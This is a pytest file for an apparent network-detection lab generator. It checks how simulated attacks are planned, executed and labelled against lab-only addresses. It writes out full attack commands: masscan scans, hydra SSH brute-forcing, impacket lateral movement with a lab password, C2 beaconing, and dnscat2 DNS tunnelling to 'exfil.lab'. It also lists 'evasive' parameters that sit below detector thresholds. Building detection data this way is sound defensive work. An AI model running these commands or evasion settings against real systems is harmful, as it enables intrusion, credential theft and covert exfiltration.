"""Tests for the PVE lab attack runner, variants and ground-truth labels."""

from __future__ import annotations

import json
import subprocess
from dataclasses import replace
from datetime import UTC, datetime

import pytest

import ndr.labgen.attacks as attacks
from ndr.labgen.attacks import (
    VARIANTS,
    assert_lab_target,
    load_variant_splits,
    plan_attacks,
    run_attack,
)
from ndr.labgen.benign import LAB_GUESTS

CLIENTS = {"10.77.0.11", "10.77.0.12", "10.77.0.13"}
ATTACKER_BY_ADDRESS = {guest.address: guest.vmid for guest in LAB_GUESTS.values()}
DEFAULT_VARIANT_SPLITS = {
    variant.variant_id: ("report" if variant.evasive else "train")
    for variants in VARIANTS.values()
    for variant in variants
}


def _write_splits(path, mapping):
    path.write_text(json.dumps({"variants": mapping}), encoding="utf-8")
    return path


@pytest.fixture(autouse=True)
def split_file(tmp_path, monkeypatch):
    """Point every planner call at an explicit, complete split file."""

    path = _write_splits(
        tmp_path / "lab-v3-splits.json", DEFAULT_VARIANT_SPLITS
    )
    monkeypatch.setattr(attacks, "DEFAULT_SPLITS_PATH", path)
    return path


def test_every_detector_has_evasive_variant():
    for detector in ("D2", "D3", "D5", "D6", "D7"):
        assert any(v.evasive for v in VARIANTS[detector]), detector


def test_evasive_params_sit_below_teammate_thresholds():
    assert all(v.params["interval_sec"] > 300 for v in VARIANTS["D5"] if v.evasive)
    assert all(v.params["attempts_per_min"] < 10 for v in VARIANTS["D3"] if v.evasive)
    assert all(v.params["query_interval_sec"] >= 10 for v in VARIANTS["D7"] if v.evasive)
    assert all(v.params.get("timing", "") in {"T1", "T2"} for v in VARIANTS["D2"] if v.evasive)


def test_attack_targets_are_lab_only():
    for ip in ("192.168.217.129", "8.8.8.8", "10.99.0.1"):
        with pytest.raises(ValueError):
            assert_lab_target(ip)
    assert_lab_target("10.77.0.10")
    assert_lab_target("10.88.0.20")


def test_run_attack_writes_labelled_run(tmp_path, monkeypatch):
    run = plan_attacks(split="train", day_start=0.0, seed=5)[0]
    monkeypatch.setattr(attacks, "_execute", lambda run, out: 0)
    ground_truth = run_attack(run, dry_run=True)
    assert ground_truth.kind == "attack"
    assert ground_truth.environment == "pve"
    assert ground_truth.cv_group == run.detector
    assert ground_truth.start_ts < ground_truth.end_ts


def test_variant_registry_rows_are_exact():
    assert {
        detector: tuple(variant.variant_id for variant in variants)
        for detector, variants in VARIANTS.items()
    } == {
        "D2": ("nmap_fast", "masscan", "nmap_slow", "nmap_horizontal"),
        "D3": (
            "hydra_ssh",
            "hydra_ftp",
            "spray",
            "hydra_slow",
            "success_after_fail",
        ),
        "D5": ("beacon_fast", "beacon_jitter", "beacon_https"),
        "D6": (
            "psexec",
            "smbexec",
            "wmiexec",
            "atexec",
            "smb_slow",
            "smb_valid_account",
        ),
        "D7": ("dns_fast", "dns_slow", "iodine", "dnscat2"),
    }
    assert VARIANTS["D5"][1].params == {"interval_sec": 600, "jitter": 0.5}
    assert VARIANTS["D6"][4].params == {"delay_sec": 120}
    assert VARIANTS["D7"][1].params == {
        "query_interval_sec": 30,
        "label_length": 24,
    }
    assert VARIANTS["D5"][2].params == {"interval_sec": 900}
    assert VARIANTS["D2"][2].params == {"timing": "T1"}


def test_only_dns_slow_is_evasive_in_d7():
    assert {v.variant_id for v in VARIANTS["D7"] if v.evasive} == {"dns_slow"}
    iodine = next(v for v in VARIANTS["D7"] if v.variant_id == "iodine")
    dnscat2 = next(v for v in VARIANTS["D7"] if v.variant_id == "dnscat2")
    assert iodine.evasive is False and iodine.params == {}
    assert dnscat2.evasive is False and dnscat2.params == {}


def test_load_variant_splits_reads_complete_file(tmp_path):
    path = _write_splits(
        tmp_path / "splits.json", DEFAULT_VARIANT_SPLITS
    )
    assert load_variant_splits(path) == DEFAULT_VARIANT_SPLITS


def test_load_variant_splits_rejects_missing_file_and_bad_maps(tmp_path):
    with pytest.raises(ValueError):
        load_variant_splits(tmp_path / "absent.json")

    unknown = dict(DEFAULT_VARIANT_SPLITS)
    unknown["not_a_variant"] = "train"
    with pytest.raises(ValueError):
        load_variant_splits(_write_splits(tmp_path / "unknown.json", unknown))

    missing = dict(DEFAULT_VARIANT_SPLITS)
    missing.pop("dns_slow")
    with pytest.raises(ValueError):
        load_variant_splits(_write_splits(tmp_path / "missing.json", missing))

    bad_value = dict(DEFAULT_VARIANT_SPLITS)
    bad_value["dns_slow"] = "calibration"
    with pytest.raises(ValueError):
        load_variant_splits(_write_splits(tmp_path / "bad.json", bad_value))

    numeric_value = dict(DEFAULT_VARIANT_SPLITS)
    numeric_value["dns_slow"] = 1
    with pytest.raises(ValueError):
        load_variant_splits(
            _write_splits(tmp_path / "numeric.json", numeric_value)
        )

    path = tmp_path / "wrong-shape.json"
    path.write_text(json.dumps({"splits": DEFAULT_VARIANT_SPLITS}), encoding="utf-8")
    with pytest.raises(ValueError):
        load_variant_splits(path)


def test_planner_raises_when_split_file_is_absent(tmp_path, monkeypatch):
    monkeypatch.setattr(
        attacks, "DEFAULT_SPLITS_PATH", tmp_path / "absent.json"
    )
    with pytest.raises(ValueError):
        plan_attacks(split="train", day_start=0.0, seed=5)


def test_planner_uses_the_split_file(tmp_path, monkeypatch):
    mapping = dict(DEFAULT_VARIANT_SPLITS)
    mapping["dns_slow"] = "train"
    mapping["dns_fast"] = "report"
    monkeypatch.setattr(
        attacks,
        "DEFAULT_SPLITS_PATH",
        _write_splits(tmp_path / "custom.json", mapping),
    )
    train = {run.variant_id for run in plan_attacks(split="train", day_start=0.0, seed=5)}
    report = {run.variant_id for run in plan_attacks(split="report", day_start=0.0, seed=5)}
    assert "dns_slow" in train and "dns_slow" not in report
    assert "dns_fast" in report and "dns_fast" not in train


def test_planner_partitions_plain_train_and_evasive_report():
    train = plan_attacks(split="train", day_start=0.0, seed=5)
    report = plan_attacks(split="report", day_start=0.0, seed=5)
    assert {run.variant_id for run in train} == {
        variant.variant_id
        for variants in VARIANTS.values()
        for variant in variants
        if not variant.evasive
    }
    assert {run.variant_id for run in report} == {
        variant.variant_id
        for variants in VARIANTS.values()
        for variant in variants
        if variant.evasive
    }
    assert plan_attacks(split="calibration", day_start=0.0, seed=5) == []
    with pytest.raises(ValueError):
        plan_attacks(split="dev", day_start=0.0, seed=5)


def test_planner_is_seeded_deterministic_and_inside_working_hours():
    first = plan_attacks(split="train", day_start=1_000_000.0, seed=9)
    assert first == plan_attacks(split="train", day_start=1_000_000.0, seed=9)
    assert first != plan_attacks(split="train", day_start=1_000_000.0, seed=10)
    for run in first + plan_attacks(split="report", day_start=1_000_000.0, seed=9):
        offset = run.start_ts - 1_000_000.0
        duration = run.end_ts - run.start_ts
        assert 8 * 3600 <= offset < 19 * 3600
        assert 60 <= duration
        if run.variant_id not in {"beacon_jitter", "beacon_https", "dns_slow"}:
            assert duration <= 900
        assert run.attacker_ip in CLIENTS
        assert ATTACKER_BY_ADDRESS[run.attacker_ip] == run.params["guest"]


def test_slow_evasive_variants_clear_their_emission_gate():
    runs = plan_attacks(split="report", day_start=0.0, seed=5)
    by_variant: dict[str, list[attacks.AttackRun]] = {}
    for run in runs:
        by_variant.setdefault(run.variant_id, []).append(run)
    for run in by_variant["beacon_jitter"]:
        assert run.end_ts - run.start_ts >= 10 * run.params["interval_sec"]
        assert run.end_ts - run.start_ts == pytest.approx(6000)
    for run in by_variant["beacon_https"]:
        assert run.end_ts - run.start_ts >= 10 * run.params["interval_sec"]
        assert run.end_ts - run.start_ts == pytest.approx(9000)
    for run in by_variant["dns_slow"]:
        assert run.end_ts - run.start_ts >= 20 * run.params["query_interval_sec"]
        assert run.end_ts - run.start_ts >= 600


@pytest.mark.parametrize("split", ["train", "report"])
def test_planner_plans_two_runs_per_variant_per_day(split):
    runs = plan_attacks(split=split, day_start=0.0, seed=5)
    counts: dict[str, int] = {}
    for run in runs:
        counts[run.variant_id] = counts.get(run.variant_id, 0) + 1
    expected = {
        variant.variant_id
        for variants in VARIANTS.values()
        for variant in variants
        if variant.evasive == (split == "report")
    }
    assert set(counts) == expected
    assert set(counts.values()) == {2}


def test_planner_differs_by_day_and_replays_the_same_day():
    def shapes(runs, day_start: float) -> list[tuple]:
        return sorted(
            (
                run.variant_id,
                round(run.start_ts - day_start, 3),
                round(run.end_ts - run.start_ts, 3),
                run.params["client"],
            )
            for run in runs
        )

    day_one = plan_attacks(split="train", day_start=0.0, seed=5)
    day_two = plan_attacks(split="train", day_start=86_400.0, seed=5)
    assert day_one == plan_attacks(split="train", day_start=0.0, seed=5)
    assert shapes(day_one, 0.0) != shapes(day_two, 86_400.0)


@pytest.mark.parametrize("split", ["train", "report"])
@pytest.mark.parametrize("seed", [1, 5, 7, 9, 42])
def test_planned_day_never_makes_the_runner_skip(split, seed):
    for day_start in (0.0, 86_400.0, 1_000_000.0):
        runs = plan_attacks(split=split, day_start=day_start, seed=seed)
        now = day_start
        skipped = 0
        for run in runs:
            if run.start_ts > now:
                now = run.start_ts
            elif now - run.start_ts > 15 * 60:
                skipped += 1
                continue
            now += run.end_ts - run.start_ts
        assert skipped == 0, (split, seed, day_start)
        for left, right in zip(runs, runs[1:]):
            assert right.start_ts >= left.end_ts
        for run in runs:
            assert 8 * 3600 <= run.start_ts - day_start
            assert run.end_ts - day_start <= 19 * 3600 + 1e-6


def test_planner_pairs_attacks_with_the_right_on_wire_peer():
    runs = plan_attacks(split="train", day_start=0.0, seed=5) + plan_attacks(
        split="report", day_start=0.0, seed=5
    )
    for run in runs:
        if run.detector == "D5":
            assert run.victim_ip == "10.88.0.20"
        elif run.detector == "D7":
            assert run.victim_ip == "10.77.0.30"
        elif run.detector == "D6":
            assert run.victim_ip == "10.77.0.40"
        else:
            assert run.victim_ip == "10.77.0.10"


@pytest.mark.parametrize(
    ("split", "ports"), [("train", {8080, 53}), ("report", {8080, 8443, 53})]
)
def test_server_bound_runs_leave_a_safe_gap(split, ports):
    by_port: dict[int, list[attacks.AttackRun]] = {}
    for run in plan_attacks(split=split, day_start=0.0, seed=5):
        if run.detector == "D5":
            port = 8443 if run.variant_id == "beacon_https" else 8080
        elif run.detector == "D7":
            port = 53
        else:
            continue
        by_port.setdefault(port, []).append(run)
    assert set(by_port) == ports
    gaps: list[float] = []
    for group in by_port.values():
        group.sort(key=lambda run: run.start_ts)
        gaps.extend(
            right.start_ts - left.end_ts
            for left, right in zip(group, group[1:])
        )
    assert gaps
    assert all(gap >= 30.0 for gap in gaps), gaps


def test_beacon_jitter_command_reaches_wan_c2(monkeypatch, tmp_path):
    captured: list[list[str]] = []

    def fake_run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess:
        captured.append(argv)
        return subprocess.CompletedProcess(argv, 0)

    monkeypatch.setattr(attacks.subprocess, "run", fake_run)
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run = next(
        run
        for run in plan_attacks(split="report", day_start=0.0, seed=5)
        if run.variant_id == "beacon_jitter"
    )
    ground_truth = run_attack(run)
    assert captured and captured[0][:2] == ["sh", "-c"]
    script = captured[0][2]
    assert "pct exec" in script
    assert "c2_listener.py" in script
    assert "beacon.py" in script
    assert "10.88.0.20" in script
    assert "--interval 600" in script
    assert "--jitter 300" in script
    assert "ss -ltnu" in script
    assert "probe_out=$(pct exec" in script
    assert "exit 75" in script
    assert "exit 76" in script
    assert script.index("NDR_ATTACK_START") < script.index("c2_listener.py")
    assert ground_truth.notes.startswith("evasive=true")
    run_json = json.loads(
        (tmp_path / ground_truth.run_id / "run.json").read_text(encoding="utf-8")
    )
    assert run_json["environment"] == "pve"
    assert run_json["source"] == "lab-v3"
    assert run_json["cv_group"] == "D5"
    assert run_json["expected_detection"] == ["D5"]


def test_dns_slow_queries_resolver_with_30s_interval_and_24char_labels(
    monkeypatch, tmp_path
):
    captured: list[list[str]] = []

    def fake_run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess:
        captured.append(argv)
        return subprocess.CompletedProcess(argv, 0)

    monkeypatch.setattr(attacks.subprocess, "run", fake_run)
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run = next(
        run
        for run in plan_attacks(split="report", day_start=0.0, seed=5)
        if run.variant_id == "dns_slow"
    )
    assert run.params["query_interval_sec"] == 30
    assert run.victim_ip == "10.77.0.30"
    run_attack(run)
    script = captured[0][2]
    assert "dns_server.py" in script
    assert "--server 10.77.0.30" in script
    assert "--domain exfil.lab" in script
    assert "--label 24" in script
    rate = float(script.split("--rate ")[1].split()[0])
    assert 1 / rate == pytest.approx(30.0)


def test_lateral_commands_use_the_password_env(monkeypatch, tmp_path):
    captured: list[list[str]] = []

    def fake_run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess:
        captured.append(argv)
        return subprocess.CompletedProcess(argv, 0)

    monkeypatch.setattr(attacks.subprocess, "run", fake_run)
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run = next(
        run
        for run in plan_attacks(split="train", day_start=0.0, seed=5)
        if run.detector == "D6"
    )
    ground_truth = run_attack(run)
    assert ground_truth.expected_detection == ["D6"]
    assert ground_truth.scenario == "lateral_movement"
    assert captured[0][:2] == ["pct", "exec"]
    script = " ".join(captured[0])
    assert "--keep-env 1" in script
    assert "NDR_LAB_SMB_PASSWORD" in script
    assert "10.77.0.40" in script


@pytest.mark.parametrize("variant", ["psexec", "smbexec", "wmiexec", "atexec"])
def test_impacket_lateral_scripts_are_pinned(variant, monkeypatch, tmp_path):
    captured: list[list[str]] = []

    def fake_run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess:
        captured.append(argv)
        return subprocess.CompletedProcess(argv, 0)

    monkeypatch.setattr(attacks.subprocess, "run", fake_run)
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run = next(
        run
        for run in plan_attacks(split="train", day_start=0.0, seed=5)
        if run.variant_id == variant
    )
    ground_truth = run_attack(run)
    assert ground_truth.expected_detection == ["D6"]
    duration = int(float(run.params["duration"]))
    argv = captured[0]
    assert argv[:8] == [
        "pct",
        "exec",
        str(run.params["guest"]),
        "--keep-env",
        "1",
        "--",
        "timeout",
        f"{duration + 5}s",
    ]
    assert argv[8:10] == ["sh", "-c"]
    target = '"LAB/labuser:${NDR_LAB_SMB_PASSWORD}@10.77.0.40"'
    env = ': "${NDR_LAB_SMB_PASSWORD:?}"'
    if variant == "smbexec":
        expected = "\n".join(
            [
                env,
                "printf 'cmd.exe /c whoami\\nexit\\n' | "
                f"timeout {duration}s impacket-smbexec {target}",
            ]
        )
    else:
        expected = "\n".join(
            [
                env,
                f"timeout {duration}s impacket-{variant} {target} "
                '"cmd.exe /c whoami"',
            ]
        )
    assert argv[10] == expected
    assert "|| true" not in argv[10]


def test_run_attack_measures_actual_window(monkeypatch, tmp_path):
    times = iter([1000.0, 1005.0])
    monkeypatch.setattr(attacks, "_execute", lambda run, out: 0)
    monkeypatch.setattr(attacks.time, "time", lambda: next(times))
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run = plan_attacks(split="train", day_start=0.0, seed=5)[0]
    ground_truth = run_attack(run)
    assert ground_truth.start_ts == datetime.fromtimestamp(1000.0, UTC)
    assert ground_truth.end_ts == datetime.fromtimestamp(1005.0, UTC)
    assert ground_truth.start_ts != run.start_ts


@pytest.mark.parametrize("exit_code", [attacks.PORT_BUSY_EXIT, attacks.PROBE_FAILED_EXIT])
def test_run_attack_aborts_without_label_when_listener_cannot_start(
    exit_code, monkeypatch, tmp_path
):
    monkeypatch.setattr(attacks, "_execute", lambda run, out: exit_code)
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run = next(
        run
        for run in plan_attacks(split="train", day_start=0.0, seed=5)
        if run.detector == "D5"
    )
    run_id = f"lab-{run.detector.lower()}-{run.variant_id}-{int(run.start_ts)}"
    with pytest.raises(attacks.LabRunAborted):
        run_attack(run)
    assert not (tmp_path / run_id / "run.json").exists()


def test_run_attack_uses_the_script_start_marker(monkeypatch, tmp_path):
    def fake_execute(run, out):
        (out / "runner.log").write_text(
            "NDR_ATTACK_START 1111.5\n", encoding="utf-8"
        )
        return 0

    times = iter([1000.0, 2000.0])
    monkeypatch.setattr(attacks, "_execute", fake_execute)
    monkeypatch.setattr(attacks.time, "time", lambda: next(times))
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run = next(
        run
        for run in plan_attacks(split="train", day_start=0.0, seed=5)
        if run.detector == "D5"
    )
    ground_truth = run_attack(run)
    assert ground_truth.start_ts == datetime.fromtimestamp(1111.5, UTC)
    assert ground_truth.end_ts == datetime.fromtimestamp(2000.0, UTC)


def test_run_attack_refuses_non_lab_targets_before_executing(monkeypatch):
    run = plan_attacks(split="train", day_start=0.0, seed=5)[0]
    executed: list[object] = []
    monkeypatch.setattr(
        attacks, "_execute", lambda run, out: executed.append(run) or 0
    )
    with pytest.raises(ValueError):
        run_attack(replace(run, victim_ip="8.8.8.8"))
    with pytest.raises(ValueError):
        run_attack(replace(run, attacker_ip="192.168.217.129"))
    assert executed == []


def _planned_run(variant_id: str, *, duration: float | None = None):
    runs = plan_attacks(split="train", day_start=0.0, seed=5) + plan_attacks(
        split="report", day_start=0.0, seed=5
    )
    run = next(run for run in runs if run.variant_id == variant_id)
    if duration is not None:
        run = replace(run, params={**run.params, "duration": duration})
    return run


def test_masscan_rate_finishes_inside_planned_duration_with_margin():
    for duration in (60.0, 78.7, 120.0, 321.6, 600.0, 900.0):
        rate = attacks._masscan_rate(duration)
        assert attacks.MASSCAN_MIN_RATE <= rate <= attacks.MASSCAN_MAX_RATE
        estimated_scan = (
            attacks.MASSCAN_PORT_COUNT * attacks.MASSCAN_PACKET_FACTOR / rate
        )
        assert estimated_scan + attacks.MASSCAN_WAIT_SEC <= duration * 0.5


def test_masscan_command_scales_rate_and_measures_actual_window(
    monkeypatch, tmp_path
):
    run = _planned_run("masscan", duration=60.0)
    assert attacks._scan_command(run) == [
        "masscan",
        "-p1-65535",
        "--rate",
        "5462",
        "--wait",
        "1",
        "10.77.0.10",
    ]
    captured: list[list[str]] = []
    times = iter([1000.0, 1024.5])

    def fake_run(argv, **kwargs):
        captured.append(argv)
        return subprocess.CompletedProcess(argv, 0)

    monkeypatch.setattr(attacks.subprocess, "run", fake_run)
    monkeypatch.setattr(attacks.time, "time", lambda: next(times))
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    ground_truth = run_attack(run)
    assert captured == [
        [
            "pct",
            "exec",
            str(run.params["guest"]),
            "--keep-env",
            "1",
            "--",
            "timeout",
            "65s",
            "masscan",
            "-p1-65535",
            "--rate",
            "5462",
            "--wait",
            "1",
            "10.77.0.10",
        ]
    ]
    assert ground_truth.end_ts.timestamp() - ground_truth.start_ts.timestamp() == (
        pytest.approx(24.5)
    )


def test_success_after_fail_sleeps_shorten_for_hydra_overhead():
    run = _planned_run("success_after_fail", duration=60.0)
    argv = attacks._brute_command(run)
    assert argv == [
        "sh",
        "-c",
        "\n".join(
            [
                ': "${NDR_LAB_SSH_PASSWORD:?}"',
                'hydra -I -l labadmin -p "lab-wrong-0" -t 1 -f '
                "ssh://10.77.0.10 || true",
                "sleep 15",
                'hydra -I -l labadmin -p "lab-wrong-1" -t 1 -f '
                "ssh://10.77.0.10 || true",
                "sleep 15",
                'hydra -I -l labadmin -p "lab-wrong-2" -t 1 -f '
                "ssh://10.77.0.10 || true",
                'sshpass -p "$NDR_LAB_SSH_PASSWORD" ssh '
                "-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
                "-o ConnectTimeout=5 -o PreferredAuthentications=password "
                "-o PubkeyAuthentication=no labadmin@10.77.0.10 true",
            ]
        ),
    ]
    syntax = subprocess.run(
        ["sh", "-n"], input=argv[2], text=True, capture_output=True
    )
    assert syntax.returncode == 0, syntax.stderr


def test_success_after_fail_final_login_fits_before_timeout():
    for duration in (60.0, 60.1, 78.7, 120.0, 500.5, 900.0):
        run = _planned_run("success_after_fail", duration=duration)
        script = attacks._brute_command(run)[2]
        lines = script.splitlines()
        hydras = [line for line in lines if line.startswith("hydra ")]
        sleeps = [
            float(line.split()[1])
            for line in lines
            if line.startswith("sleep ")
        ]
        assert len(hydras) == max(1, int(duration / 20.0))
        assert len(sleeps) == len(hydras) - 1
        worst_login_start = (
            len(hydras) * attacks.HYDRA_ATTEMPT_OVERHEAD_SEC + sum(sleeps)
        )
        timeout = int(duration) + 5.0
        assert worst_login_start + 5.0 <= timeout - 10.0, (
            duration,
            worst_login_start,
            timeout,
        )
        assert lines[-1].startswith('sshpass -p "$NDR_LAB_SSH_PASSWORD" ssh ')


def test_dnscat2_uses_single_dns_option_and_keeps_server_stdin_open(
    monkeypatch, tmp_path
):
    run = _planned_run("dnscat2", duration=300.0)
    assert attacks._tunnel_server_command(run) == (
        None,
        [
            "sh",
            "-c",
            "tail -f /dev/null | exec dnscat2-server exfil.lab",
        ],
    )
    assert attacks._tunnel_client_command(run) == [
        "dnscat2",
        "--dns",
        "server=10.77.0.30,port=53,domain=exfil.lab",
    ]
    captured: list[list[str]] = []

    def fake_run(argv, **kwargs):
        captured.append(argv)
        return subprocess.CompletedProcess(argv, 0)

    monkeypatch.setattr(attacks.subprocess, "run", fake_run)
    monkeypatch.setattr(attacks, "ATTACK_ROOT", tmp_path)
    run_attack(run)
    assert captured and captured[0][:2] == ["sh", "-c"]
    script = captured[0][2]
    assert (
        "sh -c 'tail -f /dev/null | exec dnscat2-server exfil.lab'"
        in script
    )
    assert (
        "timeout 305s dnscat2 --dns "
        "server=10.77.0.30,port=53,domain=exfil.lab" in script
    )
    assert " --dns server=10.77.0.30,port=53 exfil.lab" not in script
    syntax = subprocess.run(
        ["sh", "-n"], input=script, text=True, capture_output=True
    )
    assert syntax.returncode == 0, syntax.stderr
